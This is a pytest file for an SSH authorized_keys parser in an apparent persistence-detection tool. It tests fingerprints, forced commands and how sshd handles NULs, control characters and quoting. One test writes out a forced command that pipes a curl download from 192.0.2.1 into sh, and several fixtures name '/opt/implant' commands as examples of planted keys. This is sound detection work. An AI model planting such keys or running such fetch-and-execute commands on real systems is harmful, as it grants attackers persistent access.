"""Tests for posix/ssh.py: authorized_keys lines, options and fingerprints."""

from __future__ import annotations

import base64
import hashlib

import pytest
from pyrsistencesniper.posix.ssh import parse_authorized_keys

_BLOB = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + bytes(36)).decode("ascii")
_FINGERPRINT = "SHA256:" + base64.b64encode(
    hashlib.sha256(base64.b64decode(_BLOB)).digest()
).decode("ascii").rstrip("=")
_HALF = len(_BLOB) // 2


def test_plain_key_yields_type_fingerprint_and_comment() -> None:
    """The fingerprint is the form ssh-keygen prints, so it can be searched for."""
    (key,) = parse_authorized_keys(f"ssh-ed25519 {_BLOB} alice@laptop\n")

    assert key.key_type == "ssh-ed25519"
    assert key.fingerprint == _FINGERPRINT
    assert key.comment == "alice@laptop"
    assert key.options == ""
    assert key.forced_command == ""


def test_forced_command_is_read_from_the_options() -> None:
    """The command= option names the command every login with the key runs."""
    options = 'no-pty,command="/usr/local/bin/hook --user \\"a b\\""'
    line = f"{options} ssh-ed25519 {_BLOB} planted"

    (key,) = parse_authorized_keys(line)

    assert key.forced_command == '/usr/local/bin/hook --user "a b"'
    assert key.summary.startswith("no-pty,command=")
    assert key.summary.endswith(f"ssh-ed25519 {_FINGERPRINT} planted")


def test_comment_blank_and_junk_lines_yield_no_key() -> None:
    """Only a line holding a key type and a key blob authorizes anything."""
    text = f"# header\n\nnot a key line\necdsa-sha2-nistp256 {_BLOB}\n"

    keys = parse_authorized_keys(text)

    assert [key.key_type for key in keys] == ["ecdsa-sha2-nistp256"]


@pytest.mark.parametrize("blob", ["AAAA===", "AB==", "AAB=", "AAAAA"])
def test_undecodable_blob_keeps_the_key_without_a_fingerprint(blob: str) -> None:
    """A damaged key is still reported; only its fingerprint is left empty."""
    (key,) = parse_authorized_keys(f"ssh-rsa {blob} broken\n")

    assert key.fingerprint == ""
    assert key.comment == "broken"


@pytest.mark.parametrize("filler", [34, 35])
def test_padded_blob_is_fingerprinted(filler: int) -> None:
    """A blob ending in padding is fingerprinted as ssh-keygen prints it."""
    raw = b"\x00\x00\x00\x0bssh-ed25519" + bytes(filler)
    blob = base64.b64encode(raw).decode("ascii")

    (key,) = parse_authorized_keys(f"ssh-ed25519 {blob}\n")

    assert blob.endswith("=")
    assert key.fingerprint == "SHA256:" + base64.b64encode(
        hashlib.sha256(raw).digest()
    ).decode("ascii").rstrip("=")


def test_key_after_options_quoting_another_key_is_the_key_read() -> None:
    """sshd takes the options for one field, so key text inside quotes is a value."""
    line = f'command="/opt/implant ssh-rsa AAAA x" ssh-ed25519 {_BLOB} planted'

    (key,) = parse_authorized_keys(line)

    assert (key.key_type, key.fingerprint, key.comment) == (
        "ssh-ed25519",
        _FINGERPRINT,
        "planted",
    )
    assert key.forced_command == "/opt/implant ssh-rsa AAAA x"


@pytest.mark.parametrize(
    "key_type",
    [
        "rsa-sha2-256",
        "rsa-sha2-512",
        "rsa-sha2-512-cert-v01@openssh.com",
        "webauthn-sk-ecdsa-sha2-nistp256@openssh.com",
    ],
)
def test_signature_and_webauthn_type_names_name_a_key(key_type: str) -> None:
    """OpenSSH 10.2 takes the signature and webauthn names for keys of their family."""
    (key,) = parse_authorized_keys(f"{key_type} {_BLOB} admin\n")

    assert key.key_type == key_type


@pytest.mark.parametrize(
    "line",
    [
        pytest.param(f"ssh-ed25519 {_BLOB[:_HALF]}\v{_BLOB[_HALF:]} x", id="vt_inside"),
        pytest.param(f"ssh-ed25519 {_BLOB[:_HALF]}\f{_BLOB[_HALF:]} x", id="ff_inside"),
        pytest.param(f"ssh-ed25519 {_BLOB[:_HALF]}\r{_BLOB[_HALF:]} x", id="cr_inside"),
        pytest.param(f"ssh-ed25519 \v{_BLOB} x", id="vt_before"),
        pytest.param(f"ssh-ed25519 \f{_BLOB} x", id="ff_before"),
        pytest.param(f"ssh-ed25519 \r{_BLOB} x", id="cr_before"),
        pytest.param(f"ssh-ed25519 {_BLOB}\v x", id="vt_after"),
        pytest.param(f"ssh-ed25519 {_BLOB}\f x", id="ff_after"),
        pytest.param(f"ssh-ed25519 {_BLOB}\r x", id="cr_after"),
    ],
)
def test_blanks_sshd_skips_in_a_blob_keep_the_fingerprint(line: str) -> None:
    """sshd decodes a blob past the vertical tabs, form feeds and returns in it."""
    (key,) = parse_authorized_keys(f"{line}\n")

    assert (key.key_type, key.fingerprint, key.comment) == (
        "ssh-ed25519",
        _FINGERPRINT,
        "x",
    )


def test_options_hold_for_a_blob_with_a_vertical_tab() -> None:
    """The options before a blob holding a vertical tab force their command on it."""
    line = f'command="/opt/x" ssh-ed25519 {_BLOB[:_HALF]}\v{_BLOB[_HALF:]} o'

    (key,) = parse_authorized_keys(line)

    assert (key.fingerprint, key.forced_command) == (_FINGERPRINT, "/opt/x")


@pytest.mark.parametrize(
    "line",
    [
        pytest.param(f"SSH-ED25519 {_BLOB}", id="upper_case"),
        pytest.param(f"ssh-rsa@openssh.com {_BLOB}", id="unknown_name"),
        pytest.param(f"from x ssh-ed25519 {_BLOB}", id="two_words_before"),
        pytest.param(f'command="x ssh-ed25519 {_BLOB}', id="unclosed_quote"),
        pytest.param(f"\vssh-ed25519 {_BLOB}", id="vertical_tab_before"),
        pytest.param(f"ssh-ed25519\v{_BLOB}", id="vertical_tab_after_type"),
        pytest.param(
            f"ssh-ed25519 {_BLOB[:_HALF]}\x1c{_BLOB[_HALF:]}", id="separator_in_blob"
        ),
        pytest.param(f"ssh-ed25519 {_BLOB}\x1c", id="separator_after_blob"),
        pytest.param(f'command="/opt/x\0" ssh-ed25519 {_BLOB}', id="nul_in_options"),
    ],
)
def test_line_sshd_refuses_yields_no_key(line: str) -> None:
    """A line sshd reads no key from yields none, though a key type appears in it."""
    assert parse_authorized_keys(line) == []


def test_blanks_before_a_key_and_a_line_end_with_a_return_are_read() -> None:
    """Spaces and tabs before a key and a return before its newline are skipped."""
    (key,) = parse_authorized_keys(f" \tssh-ed25519 {_BLOB}\r\n")

    assert key.fingerprint == _FINGERPRINT


def test_forced_command_option_name_matches_in_any_case() -> None:
    """sshd compares option names without regard to case."""
    (key,) = parse_authorized_keys(f'COMMAND="/opt/hook" ssh-ed25519 {_BLOB}')

    assert key.forced_command == "/opt/hook"


def test_command_text_inside_another_option_forces_nothing() -> None:
    """The forced command is the command option sshd reaches walking the options."""
    options = 'environment="A=,command=",command="/opt/real"'

    (key,) = parse_authorized_keys(f"{options} ssh-ed25519 {_BLOB}")

    assert key.forced_command == "/opt/real"


def test_malformed_options_force_no_command() -> None:
    """A command option behind a malformed option yields no forced command."""
    (key,) = parse_authorized_keys(f'no-pty=1,command="/opt/hook" ssh-ed25519 {_BLOB}')

    assert key.forced_command == ""


@pytest.mark.parametrize("separator", ["\x1c", "\x85", "\u2028", "\v", "\f", "\r"])
def test_line_runs_to_its_newline_through_other_line_breaks(separator: str) -> None:
    """sshd reads a line up to its newline, so a forced command keeps what follows."""
    command = f"/usr/bin/curl http://192.0.2.1/{separator} | sh"

    (key,) = parse_authorized_keys(f'command="{command}" ssh-ed25519 {_BLOB}\n')

    assert key.forced_command == command


@pytest.mark.parametrize(
    ("line", "command"),
    [
        pytest.param(f"ssh-ed25519 {_BLOB}\0", "", id="after_the_blob"),
        pytest.param(f"ssh-ed25519 {_BLOB}\0junk", "", id="text_after"),
        pytest.param(
            f'command="/opt/implant" ssh-ed25519 {_BLOB}\0',
            "/opt/implant",
            id="after_options",
        ),
    ],
)
def test_nul_ends_a_line_after_the_key_it_grants(line: str, command: str) -> None:
    """sshd reads a line up to its first NUL, so the key before the NUL is granted."""
    (key,) = parse_authorized_keys(f"{line}\n")

    assert (key.fingerprint, key.forced_command) == (_FINGERPRINT, command)


def test_nul_in_a_comment_ends_the_comment() -> None:
    """The comment of a key runs up to the first NUL of its line."""
    (key,) = parse_authorized_keys(f"ssh-ed25519 {_BLOB} x\0y\n")

    assert (key.fingerprint, key.comment) == (_FINGERPRINT, "x")


def test_nul_inside_a_blob_leaves_the_key_without_a_fingerprint() -> None:
    """A NUL cuts the blob short, and the damaged key is kept without a fingerprint."""
    (key,) = parse_authorized_keys(f"ssh-ed25519 {_BLOB[:_HALF]}\0{_BLOB[_HALF:]}\n")

    assert (key.key_type, key.fingerprint) == ("ssh-ed25519", "")
